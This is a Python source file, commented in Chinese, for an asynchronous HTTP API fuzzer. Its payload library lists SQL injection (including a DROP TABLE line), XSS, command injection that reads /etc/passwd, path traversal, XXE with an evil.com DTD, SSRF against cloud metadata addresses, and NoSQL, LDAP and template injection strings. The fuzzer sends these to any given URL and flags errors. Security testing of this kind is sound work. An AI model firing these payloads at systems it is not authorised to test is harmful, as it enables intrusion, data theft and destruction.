"""
HTTP协议模糊测试框架
====================

提供HTTP/HTTPS API的自动化模糊测试能力。

功能:
- 多种变异策略
- 响应异常检测
- 覆盖率追踪
- 并发测试
- 崩溃日志记录
"""

import asyncio
import json
import logging
import random
import string
import time
from collections.abc import Callable
from dataclasses import dataclass, field
from datetime import datetime
from enum import Enum
from typing import Any, Dict, List, Optional
from urllib.parse import urljoin


logger = logging.getLogger(__name__)


class FuzzingStrategy(Enum):
    """模糊测试策略"""

    RANDOM = "random"  # 随机变异
    MUTATION = "mutation"  # 基于模板变异
    DICTIONARY = "dictionary"  # 字典攻击
    GRAMMAR = "grammar"  # 基于语法的生成
    SMART = "smart"  # 智能变异


class PayloadType(Enum):
    """Payload类型"""

    STRING = "string"
    NUMBER = "number"
    INTEGER = "integer"
    BOOLEAN = "boolean"
    ARRAY = "array"
    OBJECT = "object"
    NULL = "null"
    BINARY = "binary"


@dataclass
class FuzzPayload:
    """模糊测试Payload"""

    name: str
    original_value: Any
    fuzzed_value: Any
    payload_type: PayloadType
    strategy: FuzzingStrategy
    metadata: Dict[str, Any] = field(default_factory=dict)


@dataclass
class FuzzResult:
    """模糊测试结果"""

    request_id: str
    payload: FuzzPayload
    response_status: Optional[int]
    response_body: Optional[str]
    response_time: float
    is_crash: bool
    crash_type: Optional[str] = None
    error: Optional[str] = None
    timestamp: datetime = field(default_factory=datetime.now)


@dataclass
class FuzzingStats:
    """模糊测试统计"""

    total_requests: int = 0
    successful_requests: int = 0
    crashed_requests: int = 0
    timeout_requests: int = 0
    error_requests: int = 0
    start_time: Optional[datetime] = None
    end_time: Optional[datetime] = None

    def add_result(self, result: FuzzResult) -> None:
        self.total_requests += 1
        if result.error:
            self.error_requests += 1
        elif result.is_crash:
            self.crashed_requests += 1
        elif result.response_status is None:
            self.timeout_requests += 1
        else:
            self.successful_requests += 1


class PayloadGenerator:
    """Payload生成器"""

    # 常见漏洞Payload库
    VULN_PAYLOADS = {
        # SQL注入
        "sql_injection": [
            "' OR '1'='1",
            "' OR '1'='1' --",
            "' OR '1'='1' /*",
            "admin'--",
            "1' AND '1'='1",
            "1' UNION SELECT NULL--",
            "'; DROP TABLE users--",
            "' OR 1=1--",
            "1' ORDER BY 1--",
            "1' ORDER BY 10--",
        ],
        # XSS
        "xss": [
            "<script>alert(1)</script>",
            "<img src=x onerror=alert(1)>",
            "<svg/onload=alert(1)>",
            "javascript:alert(1)",
            "<body onload=alert(1)>",
            "<iframe src=javascript:alert(1)>",
            "{{7*7}}",
            "${7*7}",
            "<%= 7*7 %>",
        ],
        # 命令注入
        "command_injection": [
            "; ls -la",
            "| cat /etc/passwd",
            "`cat /etc/passwd`",
            "$(cat /etc/passwd)",
            "\nls -la\n",
            "; whoami",
            "| id",
            "&& id",
            "|| id",
        ],
        # 路径遍历
        "path_traversal": [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
            "....//....//....//etc/passwd",
            "..%2F..%2F..%2Fetc%2Fpasswd",
            "%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd",
            "..../",
            "..;/",
            "%c0%ae%c0%ae%c0%ae%c0%ae/etc/passwd",
        ],
        # XXE
        "xxe": [
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://evil.com/evil.dtd">]><foo>&xxe;</foo>',
            '<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd">%xxe;]>',
        ],
        # SSRF
        "ssrf": [
            "http://localhost/",
            "http://127.0.0.1/",
            "http://[::1]/",
            "http://metadata.aws.internal/",
            "http://169.254.169.254/",
            "file:///etc/passwd",
            "gopher://127.0.0.1:6379/_INFO",
        ],
        # JSON注入
        "json_injection": [
            '{"admin": true}',
            '{"admin": 1}',
            '{"username": "admin", "password": "admin"}',
            '{"$ne": null}',
            '{"$gt": ""}',
            '{"$where": "this.password.length > 0"}',
        ],
        # LDAP注入
        "ldap_injection": [
            "*)(uid=*))(|(uid=*",
            "*)(objectClass=*",
            "admin)(&(password=*)",
            "*)(cn=*",
            ")(!(&(1=1",
        ],
        # XML注入
        "xml_injection": [
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY bar "test">]><foo>&bar;</foo>',
            '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY bar SYSTEM "file:///etc/passwd">]><foo>&bar;</foo>',
        ],
        # Template Injection
        "ssti": [
            "{{7*7}}",
            "${7*7}",
            "<%= 7*7 %>",
            "{{config}}",
            "{{request}}",
            "{{self.__class__}}",
            "#{7*7}",
            "*[7*7]*",
        ],
        # NoSQL注入
        "nosql_injection": [
            '{"$ne": null}',
            '{"$gt": ""}',
            '{"$where": "1==1"}',
            "'; return db.version(); //",
            "'; db.getCollection('users').find({}).forEach(printjson); //",
        ],
        # 缓冲区溢出
        "buffer_overflow": [
            "A" * 100,
            "A" * 1000,
            "A" * 10000,
            "A" * 100000,
            "%s" * 100,
            "%.100s" * 100,
            "\x00" * 100,
            "\x41" * 1000,
        ],
        # 格式化字符串
        "format_string": ["%s%s%s%s", "%x%x%x%x", "%n%n%n%n", "%p%p%p%p", "{{{{{{{{{{"],
    }

    # 特殊字符
    SPECIAL_CHARS = [
        "\x00",
        "\x01",
        "\x02",
        "\x03",
        "\x04",
        "\x05",
        "\x06",
        "\x07",
        "\x08",
        "\x09",
        "\x0a",
        "\x0b",
        "\x0c",
        "\x0d",
        "\x0e",
        "\x0f",
        "\x10",
        "\x11",
        "\x12",
        "\x13",
        "\x14",
        "\x15",
        "\x16",
        "\x17",
        "\x18",
        "\x19",
        "\x1a",
        "\x1b",
        "\x1c",
        "\x1d",
        "\x1e",
        "\x1f",
        "\x7f",
        "\x80",
        "\xff",
    ]

    @classmethod
    def generate_payloads(
        cls, template: Any, strategy: FuzzingStrategy = FuzzingStrategy.MUTATION
    ) -> List[FuzzPayload]:
        """
        生成Payload列表

        Args:
            template: 请求模板
            strategy: 变异策略

        Returns:
            Payload列表
        """
        payloads = []

        if strategy == FuzzingStrategy.RANDOM:
            payloads.extend(cls._random_fuzz(template))
        elif strategy == FuzzingStrategy.MUTATION:
            payloads.extend(cls._mutation_fuzz(template))
        elif strategy == FuzzingStrategy.DICTIONARY:
            payloads.extend(cls._dictionary_fuzz(template))
        else:
            # 默认使用mutation
            payloads.extend(cls._mutation_fuzz(template))

        return payloads

    @classmethod
    def _random_fuzz(cls, template: Any) -> List[FuzzPayload]:
        """随机变异"""
        payloads = []

        # 生成各种类型的随机值
        for i in range(50):
            value = random.choice(
                [
                    "".join(
                        random.choices(
                            string.ascii_letters + string.digits, k=random.randint(1, 100)
                        )
                    ),
                    "".join(random.choices(string.printable, k=random.randint(1, 1000))),
                    str(random.randint(-1000000, 1000000)),
                    str(random.random()),
                    random.choice(["true", "false", "null"]),
                    random.choice(cls.SPECIAL_CHARS),
                ]
            )

            payloads.append(
                FuzzPayload(
                    name=f"random_{i}",
                    original_value=template,
                    fuzzed_value=value,
                    payload_type=PayloadType.STRING,
                    strategy=FuzzingStrategy.RANDOM,
                )
            )

        return payloads

    @classmethod
    def _mutation_fuzz(cls, template: Any) -> List[FuzzPayload]:
        """基于模板变异"""
        payloads = []

        # 针对每种漏洞类型生成Payload
        for vuln_type, vuln_list in cls.VULN_PAYLOADS.items():
            for i, value in enumerate(vuln_list):
                payloads.append(
                    FuzzPayload(
                        name=f"{vuln_type}_{i}",
                        original_value=template,
                        fuzzed_value=value,
                        payload_type=PayloadType.STRING,
                        strategy=FuzzingStrategy.MUTATION,
                        metadata={"vuln_type": vuln_type},
                    )
                )

        return payloads

    @classmethod
    def _dictionary_fuzz(cls, template: Any) -> List[FuzzPayload]:
        """字典攻击"""
        payloads = []

        # 合并所有字典
        all_words = []
        for vuln_list in cls.VULN_PAYLOADS.values():
            all_words.extend(vuln_list)

        for i, value in enumerate(all_words):
            payloads.append(
                FuzzPayload(
                    name=f"dict_{i}",
                    original_value=template,
                    fuzzed_value=value,
                    payload_type=PayloadType.STRING,
                    strategy=FuzzingStrategy.DICTIONARY,
                )
            )

        return payloads


class HTTPFuzzer:
    """
    HTTP模糊测试器

    提供异步HTTP模糊测试能力。
    """

    def __init__(
        self,
        base_url: str,
        method: str = "POST",
        headers: Optional[Dict[str, str]] = None,
        timeout: int = 30,
        max_concurrent: int = 10,
    ):
        """
        初始化模糊测试器

        Args:
            base_url: 基础URL
            method: HTTP方法
            headers: 默认请求头
            timeout: 超时时间(秒)
            max_concurrent: 最大并发数
        """
        self.base_url = base_url
        self.method = method.upper()
        self.headers = headers or {}
        self.timeout = timeout
        self.max_concurrent = max_concurrent

        # 状态
        self.stats = FuzzingStats()
        self.results: List[FuzzResult] = []
        self.crashes: List[FuzzResult] = []

        # 回调
        self.on_crash: Optional[Callable[[FuzzResult], None]] = None
        self.on_result: Optional[Callable[[FuzzResult], None]] = None

    def _detect_crash(
        self, status: Optional[int], body: Optional[str]
    ) -> tuple[bool, Optional[str]]:
        """
        检测崩溃

        Returns:
            (是否崩溃, 崩溃类型)
        """
        # 5xx错误
        if status and status >= 500:
            return True, "server_error"

        # 异常响应体
        if body:
            body_lower = body.lower()
            error_signatures = [
                "exception",
                "error",
                "stacktrace",
                "traceback",
                "nullpointer",
                "null pointer",
                "outofmemory",
                "segmentation",
                "segfault",
                "core dumped",
                "fatal",
                "crash",
                "panic",
            ]

            for sig in error_signatures:
                if sig in body_lower:
                    return True, "error_message"

        return False, None

    async def fuzz(
        self,
        endpoint: str,
        template: Dict[str, Any],
        strategy: FuzzingStrategy = FuzzingStrategy.MUTATION,
        max_requests: int = 1000,
    ) -> FuzzingStats:
        """
        执行模糊测试

        Args:
            endpoint: API端点
            template: 请求模板
            strategy: 变异策略
            max_requests: 最大请求数

        Returns:
            测试统计
        """
        self.stats = FuzzingStats()
        self.stats.start_time = datetime.now()

        # 生成Payloads
        payloads = PayloadGenerator.generate_payloads(template, strategy)

        # 限制请求数
        if len(payloads) > max_requests:
            payloads = payloads[:max_requests]

        url = urljoin(self.base_url, endpoint)

        # 并发控制
        semaphore = asyncio.Semaphore(self.max_concurrent)

        async def fuzz_one(payload: FuzzPayload) -> Any:
            async with semaphore:
                result = await self._send_request(url, payload)
                self.stats.add_result(result)
                self.results.append(result)

                if result.is_crash:
                    self.crashes.append(result)
                    if self.on_crash:
                        self.on_crash(result)

                if self.on_result:
                    self.on_result(result)

                return result

        # 执行所有请求
        await asyncio.gather(*[fuzz_one(p) for p in payloads])

        self.stats.end_time = datetime.now()
        return self.stats

    async def _send_request(self, url: str, payload: FuzzPayload) -> FuzzResult:
        """发送单个请求"""
        request_id = f"{int(time.time() * 1000)}"

        try:
            import aiohttp

            async with aiohttp.ClientSession() as session:
                start_time = time.time()

                # 构建请求
                data = self._apply_payload(payload)

                async with session.request(
                    self.method,
                    url,
                    json=data if self.method != "GET" else None,
                    params=data if self.method == "GET" else None,
                    headers=self.headers,
                    timeout=aiohttp.ClientTimeout(total=self.timeout),
                ) as response:
                    response_body = await response.text()
                    response_time = time.time() - start_time

                    is_crash, crash_type = self._detect_crash(response.status, response_body)

                    return FuzzResult(
                        request_id=request_id,
                        payload=payload,
                        response_status=response.status,
                        response_body=response_body,
                        response_time=response_time,
                        is_crash=is_crash,
                        crash_type=crash_type,
                    )

        except TimeoutError:
            return FuzzResult(
                request_id=request_id,
                payload=payload,
                response_status=None,
                response_body=None,
                response_time=self.timeout,
                is_crash=True,
                crash_type="timeout",
            )

        except Exception as e:
            return FuzzResult(
                request_id=request_id,
                payload=payload,
                response_status=None,
                response_body=None,
                response_time=0,
                is_crash=False,
                error=str(e),
            )

    def _apply_payload(self, payload: FuzzPayload) -> Dict[str, Any]:
        """将Payload应用到模板"""
        # 简化实现：直接替换值
        return {"data": payload.fuzzed_value}

    def get_report(self) -> Dict[str, Any]:
        """生成测试报告"""
        duration = None
        if self.stats.start_time and self.stats.end_time:
            duration = (self.stats.end_time - self.stats.start_time).total_seconds()

        return {
            "summary": {
                "total_requests": self.stats.total_requests,
                "successful": self.stats.successful_requests,
                "crashed": self.stats.crashed_requests,
                "timeout": self.stats.timeout_requests,
                "errors": self.stats.error_requests,
                "duration": duration,
                "crash_rate": self.stats.crashed_requests / max(1, self.stats.total_requests),
            },
            "crashes": [
                {
                    "request_id": r.request_id,
                    "payload_name": r.payload.name,
                    "status": r.response_status,
                    "crash_type": r.crash_type,
                    "response_time": r.response_time,
                    "timestamp": r.timestamp.isoformat(),
                }
                for r in self.crashes
            ],
        }


# 便捷函数
async def fuzz_api(
    url: str,
    endpoint: str,
    template: Dict[str, Any],
    strategy: FuzzingStrategy = FuzzingStrategy.MUTATION,
) -> Dict[str, Any]:
    """
    便捷函数: 模糊测试API

    Args:
        url: 基础URL
        endpoint: API端点
        template: 请求模板
        strategy: 变异策略

    Returns:
        测试报告
    """
    fuzzer = HTTPFuzzer(url)
    await fuzzer.fuzz(endpoint, template, strategy)
    return fuzzer.get_report()


__all__ = [
    "HTTPFuzzer",
    "PayloadGenerator",
    "FuzzingStrategy",
    "PayloadType",
    "FuzzPayload",
    "FuzzResult",
    "FuzzingStats",
    "fuzz_api",
]
